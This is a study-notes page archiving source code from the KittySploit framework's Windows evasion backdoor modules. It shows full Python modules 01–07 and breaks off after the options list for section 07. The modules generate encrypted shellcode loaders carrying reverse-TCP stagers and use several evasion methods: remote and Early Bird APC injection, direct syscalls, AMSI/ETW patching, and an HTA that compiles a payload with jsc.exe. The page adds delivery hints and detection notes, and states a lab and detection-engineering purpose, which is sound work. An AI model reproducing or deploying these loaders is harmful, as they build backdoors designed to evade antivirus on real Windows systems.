| **Series** | Mal-Dev |
| **Source** | KittySploit Framework — SIA-IOTechnology (GitHub) |
| **Source URL** | https://github.com/SIA-IOTechnology/Kittysploit-framework/tree/main/modules/backdoors/windows/evasion |
| **Date** | 2026 |

# KittySploit Windows Evasion Modules

> Archived from the [KittySploit Framework](https://github.com/SIA-IOTechnology/Kittysploit-framework) repository (`modules/backdoors/windows/evasion/`), with full attribution — all credit for the code belongs to the KittySploit authors and the referenced projects. Explanations are added study notes for understanding how each module and its underlying technique works. Everything here is for authorized lab research and detection engineering only.

## What this folder is

The `evasion` folder holds **19 KittySploit backdoor modules** that generate Windows payloads/loaders with a different anti-detection trick each. They are plugin definitions, not full implementations: each file declares a `Module(Backdoor)` class with its metadata and options, then `run()` hands the selected payload to a builder in `lib.compile.*` which produces the actual C or Zig source, encrypts the shellcode, and cross-compiles a Windows PE with the framework's Zig toolchain (a few produce `.hta` or `.ps1` scripts instead).

| # | Module | File | Evasion idea |
|---|--------|------|--------------|
| 01 | Callback Execution | `callback_execution_evasion.py` | Runs shellcode through `EnumWindows` or a timer-queue callback instead of `CreateThread` |
| 02 | Classic Remote Injection | `classic_remote_injection_evasion.py` | `VirtualAllocEx` → `WriteProcessMemory` → `CreateRemoteThread` into a chosen PID |
| 03 | Defender JS.Net + HTA | `defender_js_hta_evasion.py` | HTA drops + compiles JScript.NET with `jsc.exe` at runtime |
| 04 | Direct Syscalls | `direct_syscall_evasion.py` | Native `syscall` stubs resolved at runtime to skip hooked ntdll exports |
| 05 | Early Bird APC | `early_bird_evasion.py` | APC queued to a suspended process before its entry point runs |
| 06 | Encrypted Dropper | `encrypted_dropper_evasion.py` | Minimal in-process decrypt → `VirtualAlloc` → `CreateThread` loader |
| 07 | ETW / AMSI Patch | `etw_amsi_patch_evasion.py` | Patches `AmsiScanBuffer` and `EtwEventWrite` in-process |
| 08 | Process Herpaderping | `herpaderping_evasion.py` | Runs from a mapped image after overwriting the on-disk file with a decoy |
| 09 | Module Stomping | `module_stomping_evasion.py` | Overwrites a loaded DLL's `.text` section with shellcode |
| 10 | ntdll Unhooking | `ntdll_unhooking_evasion.py` | Restores ntdll's `.text` from disk to strip userland hooks |
| 11 | PowerShell Stager | `powershell_stager_evasion.py` | `.ps1` stager with AMSI/ETW bypasses, ScriptBlock logging neutering, gzip wrapper |
| 12 | Process Hollowing | `process_hollowing_evasion.py` | Hollows a suspended host and redirects its entry point |
| 13 | Sandbox Evasion | `sandbox_evasion_loader_evasion.py` | Resource/mouse/timing heuristics gate execution |
| 14 | Sleep Obfuscation | `sleep_obfuscation_evasion.py` | Ekko/Foliage-style encrypted, no-access memory during sleep |
| 15 | sRDI Reflective DLL | `srdi_evasion.py` | Wraps payload in a DLL, converts it to position-independent reflective shellcode |
| 16 | Indirect Syscalls | `syscall_indirect_evasion.py` | Resolves SSNs with Hell's Gate and invokes them through an ntdll `syscall` gadget |
| 17 | Thread Pool Injection | `threadpool_injection_evasion.py` | Runs shellcode as a `TpAllocWait`/`TpSetWait` thread-pool callback |
| 18 | XOR Shellcode Runner | `xor_shellcode_runner_evasion.py` | Pure Zig runner: XOR-encrypted shellcode, RW→RX, `CreateThread` |
| 19 | Zig Shell | `zig_shell_evasion.py` | Pure Zig reverse shell with no shellcode, optional sleep + XOR-encoded host |

## Shared module anatomy

Every file follows the same KittySploit module pattern:

- `from kittysploit import *` brings in the framework base class (`Backdoor`), option types (`OptString`, `OptPort`, `OptInteger`, `OptBool`, `OptChoice`), enums (`Platform`, `Arch`, `SessionType`) and print helpers.
- `__info__` is the module metadata: display name, description, author, platform/architecture, tags, and references. Some modules also declare a `session_type` and matching `listener`.
- Options are class attributes. The third argument marks required options; `OptChoice` lists allowed values; `advanced=True` hides "save source" toggles.
- `run()` is the module entry point. It reads options with `option_value(self, "name")`, generates raw payload bytes with `generate_payload_bytes(self)`, then passes them to a technique-specific builder.

The shared helpers do most of the heavy lifting:

- `build_encrypted_c_backdoor` / `build_encrypted_zig_backdoor` wrap the whole pipeline: generate the configured payload, encrypt it with the chosen cipher (ChaCha20 or RC4), embed the ciphertext + key/IV into generated C or Zig source, and cross-compile it into a Windows PE.
- `compile_c_pe` / `compile_zig_pe` invoke the Zig compiler (Zig can compile C and Zig targeting Windows) with the chosen optimization level, PE subsystem, and stripped/static flags.
- `prepare_exe_output` creates the output folder and filename under the framework's output directory; `write_out_dir` does the same for HTA/PS1 outputs.

Options that repeat across most modules:

- `payload_path` + `lhost` + `lport` — which staged payload to embed (default `payloads/stagers/windows/x86/reverse_tcp`) and its connect-back settings.
- `cipher` — `chacha` (ChaCha20) or `rc4` for the embedded payload encryption.
- `sleep` — delay in milliseconds before execution; meant to outlast sandbox analysis windows and short-lived AV scans.
- `optimization` — Zig optimization mode; `ReleaseSmall` (the usual default) minimizes the PE's size.
- `windows_subsystem` — `windows` builds a GUI-subsystem PE with no console window; `console` keeps a console for debugging.
- `save_source` — writes the generated C/Zig source beside the EXE so the loader logic can be studied.

## 01 · Callback Execution Evasion

**File:** `callback_execution_evasion.py` — **Output:** `callback_exec.exe` (+ `callback_exec.zig`)

**Technique.** Instead of creating a thread with `CreateThread`, the loader registers the shellcode entry point as a callback the OS invokes for legitimate reasons. Two modes are exposed:

- `enum_windows` — `EnumWindows` enumerates top-level windows and calls the supplied callback for each until it returns `FALSE`. The shellcode pointer is passed as the callback, so user32 itself transfers control to it.
- `timer_queue` — `CreateTimerQueueTimer` queues a wait callback that fires after an interval (and optionally repeats). The shellcode pointer becomes the timer callback, executed by an OS timer worker thread.

Both paths make the execution arrive through a call stack rooted in a legitimate API rather than a direct `CreateThread` on private memory — a common heuristic for detecting loaders.

**How the module works.** It builds a `CallbackExecutionBuilder` with the chosen cipher, sleep (default 5000 ms) and callback method, then calls `build_encrypted_zig_backdoor`, which emits the Zig implementation and compiles it to `callback_exec.exe`. The raw reverse-TCP shellcode from `payload_path` is embedded encrypted with ChaCha20 or RC4.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `cipher`, `exec_method` (`enum_windows` | `timer_queue`), `sleep`, `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** Look for `EnumWindows`/`CreateTimerQueueTimer` callbacks whose address lies in private, unbacked executable memory (or a freshly mapped region) instead of a loaded module. Timer-queue callbacks are visible in memory and often in thread start analysis; an `EnumWindows` callback that never returns to user32 normally is also anomalous. Reference: `Awesome-EDR-Evasion/Codes/12_callback_execution.c`.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_zig_backdoor, option_value
from lib.compile.callback_execution import CallbackExecutionBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Callback Execution Evasion",
        "description": (
            "Run decrypted shellcode through a Windows callback API (EnumWindows or "
            "CreateTimerQueueTimer) instead of CreateThread."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://github.com/JoasASantos/Awesome-EDR-Evasion/blob/main/Codes/12_callback_execution.c",
        ],
    }

    payload_path = OptString("payloads/stagers/windows/x86/reverse_tcp", "Payload path", True)
    lhost = OptString("127.0.0.1", "LHOST", True)
    lport = OptPort(4444, "LPORT", True)
    encoder = OptString("", "Encoder (optional)", False)
    cipher = OptChoice("chacha", "Cipher", True, ["chacha", "rc4"])
    exec_method = OptChoice(
        "enum_windows",
        "Callback API used to run shellcode",
        False,
        ["enum_windows", "timer_queue"],
    )
    sleep = OptInteger(5000, "Sleep ms before callback", False)
    output_name = OptString("callback_exec.exe", "Output filename", False)
    optimization = OptChoice("ReleaseSmall", "Optimization", False, ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"])
    save_source = OptBool(False, "Save C source", False, advanced=True)
    windows_subsystem = OptChoice("windows", "Subsystem", False, ["windows", "console"])

    def run(self):
        builder = CallbackExecutionBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
            method=str(option_value(self, "exec_method") or "enum_windows"),
        )
        return build_encrypted_zig_backdoor(
            self,
            builder,
            output_name="callback_exec.exe",
            save_source_name="callback_exec.zig",
        )
```

## 02 · Classic Remote Shellcode Injection

**File:** `classic_remote_injection_evasion.py` — **Output:** `remote_inject.exe` (+ `remote_inject.zig`)

**Technique.** The textbook process-injection chain:

1. Open the target process (`OpenProcess`).
2. Allocate executable memory inside it (`VirtualAllocEx`).
3. Write the shellcode (`WriteProcessMemory`).
4. Start execution in the target (`CreateRemoteThread`).

The module only injects into the PID supplied at runtime via `target_pid`; if it is not set the module refuses to run.

**How the module works.** `ClassicRemoteInjectionBuilder` handles the Zig source for the injector; `build_encrypted_zig_backdoor` supplies the encrypted payload. `target_pid` is forwarded to the builder as a compile-time constant, and the module defaults to the `console` subsystem so the operator can see status output. A `sleep` option (default 0) adds a delay before injection.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `target_pid` (required), `cipher`, `sleep`, `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** The big signals are cross-process access with the `PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD` rights combination, executable private pages appearing in the remote process, and a remote thread whose start address is not backed by any image on disk. Call-stack telemetry (ETW-TI) shows a thread starting in unbacked memory. Reference: `Awesome-EDR-Evasion/Codes/03_dll_injection_classica.c`.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_zig_backdoor, option_value
from lib.compile.classic_remote_injection import ClassicRemoteInjectionBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Classic Remote Shellcode Injection",
        "description": (
            "Build an injector EXE that decrypts shellcode and injects it into a remote "
            "process via VirtualAllocEx/WriteProcessMemory/CreateRemoteThread."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://github.com/JoasASantos/Awesome-EDR-Evasion/blob/main/Codes/03_dll_injection_classica.c",
        ],
    }

    payload_path = OptString("payloads/stagers/windows/x86/reverse_tcp", "Payload path", True)
    lhost = OptString("127.0.0.1", "LHOST", True)
    lport = OptPort(4444, "LPORT", True)
    encoder = OptString("", "Encoder (optional)", False)
    target_pid = OptInteger(0, "Target process PID (required at runtime)", True)
    cipher = OptChoice("chacha", "Cipher", True, ["chacha", "rc4"])
    sleep = OptInteger(0, "Sleep ms before injection", False)
    output_name = OptString("remote_inject.exe", "Output filename", False)
    optimization = OptChoice("ReleaseSmall", "Optimization", False, ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"])
    save_source = OptBool(False, "Save C source", False, advanced=True)
    windows_subsystem = OptChoice("console", "Subsystem", False, ["windows", "console"])

    def run(self):
        pid = int(option_value(self, "target_pid") or 0)
        if pid <= 0:
            print_error("Set target_pid to the victim process ID.")
            return False

        builder = ClassicRemoteInjectionBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        return build_encrypted_zig_backdoor(
            self,
            builder,
            build_source_kwargs={"target_pid": pid},
            output_name="remote_inject.exe",
            save_source_name="remote_inject.zig",
            subsystem=str(option_value(self, "windows_subsystem") or "console"),
        )
```

## 03 · Windows Defender Evasive JS.Net and HTA

**File:** `defender_js_hta_evasion.py` — **Output:** random `<name>.hta`

**Technique.** A two-stage, fileless-leaning LOLBin chain that moves execution into a runtime compiler:

1. An `.hta` (HTML Application) is delivered to the target; `mshta.exe` executes its script when opened or invoked.
2. The HTA script writes a JScript.NET source file to `%TEMP%`.
3. It calls the .NET Framework's JScript compiler, `jsc.exe` (present with .NET Framework installs), to turn that source into an EXE.
4. The compiled EXE embeds the generated shellcode and runs it via dynamic P/Invoke — resolving `VirtualAlloc` and `CreateThread` from `kernel32` at runtime.

Because the malicious logic is assembled from script + a compiler at runtime, static signatures on the delivered HTA have little to match, and the final payload is a locally compiled .NET binary rather than a known loader.

**How the module works.** Unlike the PE modules, this one does not use the Zig builder helpers. It generates shellcode bytes with `generate_payload_bytes`, then `build_defender_js_hta` builds the HTA text with the payload embedded. Output filename is either the configured `output_name` or a random 3–10 letter `.hta` name. The `arch` option is passed to `jsc.exe` as its platform target (`/platform:x86|x64|anycpu`); `auto` leaves the choice to the toolchain.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `arch` (`auto` | `x86` | `x64` | `anycpu`), `output_name`.

**Detection notes.** `mshta.exe` spawning `jsc.exe` (or any compiler), especially with the compiler writing to `%TEMP%`, is a high-signal LOLBin chain. Also watch for `.hta` files outside normal business paths, network connections from `mshta.exe`, .NET binaries performing `VirtualAlloc` + `CreateThread` with RWX pages, and `jsc.exe` process creation in general. References: LOLBAS `Jsc`, MITRE `T1218.005` (Mshta). Authors credited: sinmygit, Shelby Pace, KittySploit.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Microsoft Windows Defender evasive JS.Net and HTA.

Generates an HTA that writes a JScript.NET source file to %TEMP%, compiles it
with the system jsc.exe, and executes the resulting EXE containing embedded
shellcode (VirtualAlloc + CreateThread).
"""

import random
import string

from kittysploit import *
from lib.compile.backdoor_helpers import generate_payload_bytes, option_value, report_payload_size
from lib.compile.defender_js_hta import build_defender_js_hta


class Module(Backdoor):
    __info__ = {
        "name": "Windows Defender Evasive JS.Net and HTA",
        "description": (
            "Generate an HTA that writes and compiles a JScript.NET file containing "
            "shellcode on the target machine. The compiled EXE executes the payload "
            "via dynamic P/Invoke (VirtualAlloc/CreateThread). RC4 or HTTPS payloads "
            "are recommended for best results against Defender."
        ),
        "author": ["sinmygit", "Shelby Pace", "KittySploit"],
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://lolbas-project.github.io/lolbas/Binaries/Jsc/",
        ],
        "tags": ["windows", "defender", "hta", "jscript", "jsc", "evasion", "lolbin"],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    arch = OptChoice(
        "auto",
        "jsc.exe /platform target",
        False,
        ["auto", "x86", "x64", "anycpu"],
    )
    output_name = OptString("", "Output HTA filename (random .hta if empty)", False)

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def _random_hta_name(self) -> str:
        length = random.randint(3, 10)
        return "".join(random.choice(string.ascii_letters) for _ in range(length)) + ".hta"

    def run(self):
        shellcode = generate_payload_bytes(self)
        if not shellcode:
            return False
        report_payload_size(shellcode)

        arch_opt = str(option_value(self, "arch") or "auto").lower()
        selected_arch = None if arch_opt == "auto" else arch_opt

        hta_content = build_defender_js_hta(
            self,
            shellcode=shellcode,
            arch=selected_arch,
        )
        if not hta_content:
            return False

        filename = str(option_value(self, "output_name") or "").strip()
        if not filename:
            filename = self._random_hta_name()
        if not filename.lower().endswith(".hta"):
            filename += ".hta"

        self.write_out_dir(filename, hta_content)
        print_success(f"Generated: {filename}")
        print_info(
            "Delivery: mshta.exe or double-click the HTA on the target. "
            "Requires .NET Framework with jsc.exe (LOLBin)."
        )
        print_info(
            f"Payload: {option_value(self, 'payload_path')} | "
            f"Arch: {selected_arch or 'auto'} | "
            f"LHOST: {option_value(self, 'lhost')}:{option_value(self, 'lport')}"
        )
        print_warning("Use only on authorized systems. Start a matching listener before delivery.")
        return True
```

## 04 · Direct Windows Syscall Evasion

**File:** `direct_syscall_evasion.py` — **Output:** `syscall_evasion.exe` (+ `main.c`)

**Technique.** EDR products commonly hook user-mode API functions in `ntdll.dll` (`NtAllocateVirtualMemory`, `NtWriteVirtualMemory`, `NtProtectVirtualMemory`, `NtCreateThreadEx`, …) to inspect arguments before the kernel sees them. A direct-syscall loader bypasses those hooks by issuing the `syscall` instruction itself:

- It resolves the target `Zw*`/`Nt*` functions at runtime and extracts their system service numbers (SSNs) from ntdll (the classic Hell's Gate approach: parse the ntdll export table, cross-check syscall stubs to derive the number, or sort stub addresses).
- It then executes `syscall` from inline-assembly stubs located **inside the loader's own image**, so the hooked prologue in ntdll is never executed.

**How the module works.** `SyscallEvasionBuilder` encrypts the raw payload with ChaCha20 or RC4 (base64-encoded in the generated C), stores the key/IV, and produces `main.c` with the syscall loader. `compile_c_pe` compiles that C with Zig. A default 20-second `sleep` runs before the shellcode does, and `builder.seed` (a randomized value printed at the end) is used by the generated source for syscall resolution. `save_source` writes `main.c` so the stub logic can be inspected.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `cipher`, `sleep` (default 20000), `output_name`, `optimization`, `save_source`.

**Detection notes.** The canonical signal is a `syscall` instruction executing from an address that is not inside `ntdll.dll` (kernel-visible via instrumentation or ETW-TI), plus call stacks that return into unbacked/private memory after a native API. Defenders also compare the in-memory ntdll stubs with disk and look for SSN discovery loops (export table walking and stub sorting). References: `Yaz (kensh1ro)`, `Awesome-EDR-Evasion`, MITRE `T1106`-adjacent native API activity.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Direct Windows syscall evasion loader.

Direct syscall evasion technique: resolves Zw* stubs from
ntdll at runtime, invokes direct syscalls to allocate/write/execute shellcode,
and encrypts the embedded payload (ChaCha20 or RC4).

Compiled with the framework Zig toolchain (cross-compiles C + inline asm to PE).
"""

from kittysploit import *
from lib.compile.backdoor_helpers import (
    compile_c_pe,
    generate_payload_bytes,
    option_value,
    prepare_exe_output,
    report_payload_size,
)
from lib.compile.syscall_evasion import SyscallEvasionBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Direct Windows Syscall Evasion",
        "description": (
            "Generate a Windows x64 EXE that evades userland hooks by calling direct "
            "syscalls (NtAllocateVirtualMemory, NtWriteVirtualMemory, etc.). "
            "Shellcode is encrypted (ChaCha20 or RC4) and base64-encoded. "
            "Prefer HTTPS/RC4 payloads and high SLEEP values for better evasion."
        ),
        "author": ["Yaz (kensh1ro)", "KittySploit"],
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    cipher = OptChoice("chacha", "Shellcode encryption type", True, ["chacha", "rc4"])
    sleep = OptInteger(20000, "Sleep time in milliseconds before executing shellcode", False)
    output_name = OptString("syscall_evasion.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated C source alongside the EXE", False, advanced=True)

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        raw_payload = generate_payload_bytes(self)
        if not raw_payload:
            return False

        report_payload_size(raw_payload)

        builder = SyscallEvasionBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        encoded, key, iv = builder.encrypt_payload(raw_payload)
        source = builder.build_source(encoded, key, iv)

        out_dir, exe_name = prepare_exe_output(
            self,
            "backdoors/windows/evasion",
            str(option_value(self, "output_name") or "syscall_evasion.exe"),
        )
        exe_path = out_dir / exe_name

        if option_value(self, "save_source"):
            src_path = out_dir / "main.c"
            src_path.write_text(source, encoding="utf-8")
            print_success(f"C source saved: {src_path}")

        ok = compile_c_pe(
            source=source,
            exe_path=exe_path,
            headers_dir=str(SyscallEvasionBuilder.headers_directory()),
            framework=getattr(self, "framework", None),
            optimization=str(option_value(self, "optimization") or "ReleaseSmall"),
        )

        if ok and exe_path.is_file():
            size = exe_path.stat().st_size
            print_success(f"Backdoor executable generated: {exe_path} ({size} bytes)")
            print_info(
                f"Cipher: {option_value(self, 'cipher')} | "
                f"Sleep: {option_value(self, 'sleep')} ms | "
                f"Syscall seed: 0x{builder.seed:x}"
            )
            print_warning("Use only on authorized systems. Start a matching listener before running the EXE.")
            return True

        print_error("PE compilation failed. Ensure Zig is installed (core/lib/compiler/zig_executable or PATH).")
        return False
```

## 05 · Early Bird APC Evasion

**File:** `early_bird_evasion.py` — **Output:** `early_bird.exe` (+ `early_bird.c`)

**Technique.** Early Bird is an APC-injection variant (MITRE `T1055.004`, Asynchronous Procedure Call). The loader starts a target process suspended with `CREATE_SUSPENDED` (default `C:\Windows\System32\notepad.exe`), allocates and writes the shellcode into it, then calls `QueueUserAPC` on the new process's primary thread. When `ResumeThread` is called, the queued APC runs **before** the process entry point — and generally before the target process has finished loading all of its EDR-instrumented DLLs, giving the payload a cleaner memory space to run in.

**How the module works.** It uses `EarlyBirdBuilder` with the chosen cipher and a default 5000 ms sleep before resuming the thread, and `build_encrypted_c_backdoor` passes the host path (`target_process`) into the generated C source. The resulting PE is `early_bird.exe` (default `windows` subsystem hides the console); `save_source` keeps `early_bird.c`.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `target_process`, `cipher`, `sleep`, `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** Watch for processes created suspended and then written to / queued APC from another process before their first thread resumes, APC callback addresses outside any mapped image, and normal-looking host processes (notepad, etc.) spawned by unusual parents with no window/UI activity. Kernel/ETW callbacks on `NtQueueApcThread`/`QueueUserAPC` with remote targets are strong telemetry.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Early Bird APC injection evasion loader.

Creates a suspended process, writes shellcode remotely, queues an APC on the
primary thread, and resumes — the APC runs before the process entry point.
"""

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_c_backdoor, option_value
from lib.compile.early_bird import EarlyBirdBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Early Bird APC Evasion",
        "description": (
            "Generate a Windows x64 EXE that performs Early Bird injection: "
            "CREATE_SUSPENDED, WriteProcessMemory, QueueUserAPC on the main thread, ResumeThread."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://attack.mitre.org/techniques/T1055/004/",
        ],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    target_process = OptString(
        r"C:\Windows\System32\notepad.exe",
        "Suspended host process path",
        False,
    )
    cipher = OptChoice("chacha", "Shellcode encryption type", True, ["chacha", "rc4"])
    sleep = OptInteger(5000, "Sleep milliseconds before resuming thread", False)
    output_name = OptString("early_bird.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated C source alongside the EXE", False, advanced=True)
    windows_subsystem = OptChoice(
        "windows",
        "PE subsystem (windows hides console)",
        False,
        ["windows", "console"],
    )

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        builder = EarlyBirdBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        ok = build_encrypted_c_backdoor(
            self,
            builder,
            build_source_kwargs={"target_path": str(option_value(self, "target_process"))},
            output_name="early_bird.exe",
            save_source_name="early_bird.c",
        )
        if ok:
            print_info(
                f"Target: {option_value(self, 'target_process')} | "
                f"Cipher: {option_value(self, 'cipher')} | Sleep: {option_value(self, 'sleep')} ms"
            )
        return ok
```

## 06 · Encrypted Shellcode Dropper Evasion

**File:** `encrypted_dropper_evasion.py` — **Output:** `encrypted_dropper.exe` (+ `dropper_main.c`)

**Technique.** The simplest self-contained loader class: no injection, no syscalls, no callback tricks. It allocates memory in its own process, copies the decrypted shellcode in, flips the page protection to executable, and starts a thread. This module focuses on defeating static signatures and naive sandboxes:

- The embedded shellcode is base64-encoded and encrypted with ChaCha20 (or RC4), so the payload bytes never appear on disk.
- A pre-execution `sleep` (default 15000 ms) delays any runtime behavior, aiming to outlast automated sandbox analysis.
- The default PE is GUI-subsystem (`windows`), so no console window flashes.

**How the module works.** `EncryptedDropperBuilder.encrypt_payload` returns `encoded, key, iv`, and `build_source` emits C using standard Win32 calls (`VirtualAlloc`, `VirtualProtect`, `CreateThread`). The C is compiled through Zig (`compile_c_pe`), with `SyscallEvasionBuilder.headers_directory()` supplying headers. `save_source` writes `dropper_main.c`.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `cipher`, `sleep` (default 15000), `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** Baseline memory signals: `VirtualAlloc` → write → `VirtualProtect` to RX/RWX → thread start address in private memory. High-entropy or base64 blobs plus long initial sleeps with no user activity are typical sandbox-evasion patterns. This module is the reference point against which the more advanced loaders in this folder are measured.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Encrypted shellcode dropper (Win32 API).

Minimal Windows x64 EXE: base64 payload, RC4/ChaCha20 decrypt, VirtualAlloc,
VirtualProtect, CreateThread. No inline syscall stubs — simpler than syscall loaders.
"""

from kittysploit import *
from lib.compile.backdoor_helpers import (
    compile_c_pe,
    generate_payload_bytes,
    option_value,
    prepare_exe_output,
    report_payload_size,
)
from lib.compile.encrypted_dropper import EncryptedDropperBuilder
from lib.compile.syscall_evasion import SyscallEvasionBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Encrypted Shellcode Dropper Evasion",
        "description": (
            "Generate a Windows x64 EXE that decrypts embedded shellcode in memory "
            "and executes it via VirtualAlloc/VirtualProtect/CreateThread. "
            "Uses ChaCha20 or RC4 encryption with optional pre-execution sleep."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    cipher = OptChoice("chacha", "Shellcode encryption type", True, ["chacha", "rc4"])
    sleep = OptInteger(15000, "Sleep time in milliseconds before executing shellcode", False)
    output_name = OptString("encrypted_dropper.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated C source alongside the EXE", False, advanced=True)
    windows_subsystem = OptChoice(
        "windows",
        "PE subsystem (windows hides console)",
        False,
        ["windows", "console"],
    )

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        raw_payload = generate_payload_bytes(self)
        if not raw_payload:
            return False

        report_payload_size(raw_payload)

        builder = EncryptedDropperBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        encoded, key, iv = builder.encrypt_payload(raw_payload)
        source = builder.build_source(encoded, key, iv)

        out_dir, exe_name = prepare_exe_output(
            self,
            "backdoors/windows/evasion",
            str(option_value(self, "output_name") or "encrypted_dropper.exe"),
        )
        exe_path = out_dir / exe_name

        if option_value(self, "save_source"):
            src_path = out_dir / "dropper_main.c"
            src_path.write_text(source, encoding="utf-8")
            print_success(f"C source saved: {src_path}")

        subsystem = str(option_value(self, "windows_subsystem") or "windows")
        ok = compile_c_pe(
            source=source,
            exe_path=exe_path,
            headers_dir=str(SyscallEvasionBuilder.headers_directory()),
            framework=getattr(self, "framework", None),
            optimization=str(option_value(self, "optimization") or "ReleaseSmall"),
            windows_subsystem=subsystem,
        )

        if ok and exe_path.is_file():
            size = exe_path.stat().st_size
            print_success(f"Backdoor executable generated: {exe_path} ({size} bytes)")
            print_info(
                f"Cipher: {option_value(self, 'cipher')} | "
                f"Sleep: {option_value(self, 'sleep')} ms | Subsystem: {subsystem}"
            )
            print_warning("Use only on authorized systems. Start a matching listener before running the EXE.")
            return True

        print_error("PE compilation failed. Ensure Zig is installed (core/lib/compiler/zig_executable or PATH).")
        return False
```

## 07 · ETW / AMSI Patch Evasion

**File:** `etw_amsi_patch_evasion.py` — **Output:** `etw_amsi_patch.exe` (+ `etw_amsi_patch.c`)

**Technique.** Two core Windows security telemetry providers are disabled in the loader's own process before the payload runs:

- **AMSI** (`amsi.dll!AmsiScanBuffer`) — the Antimalware Scan Interface is what PowerShell, JScript, VBScript, .NET and Office use to submit content to the registered AV for scanning. Patching the function's prologue (typically `mov eax, S_OK; ret` or `xor eax,eax; ret`) makes every scan immediately return "clean".
- **ETW** (`ntdll.dll!EtwEventWrite`) — the Event Tracing for Windows write routine. Making it return immediately (e.g. `ret 8` / `xor eax,eax; ret`) stops the process from emitting .NET/AMSI/Defender ETW events, blinding telemetry that defenders rely on.

The module lets you enable either patch or both (at least one is required), and adds a `sleep` after patching before the thread with the shellcode starts.

**How the module works.** `EtwAmsiPatchBuilder` takes the cipher and sleep; `build_encrypted_c_backdoor` passes `patch_amsi` and `patch_etw` into the generated C, encrypts the payload, and compiles it to `etw_amsi_patch.exe`. `save_source` keeps `etw_amsi_patch.c`.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `patch_amsi` (default true), `patch_etw` (default true), `cipher`, `sleep` (default 3000), `output_name`, `optimization`, `save_source`, `windows_subsystem`.

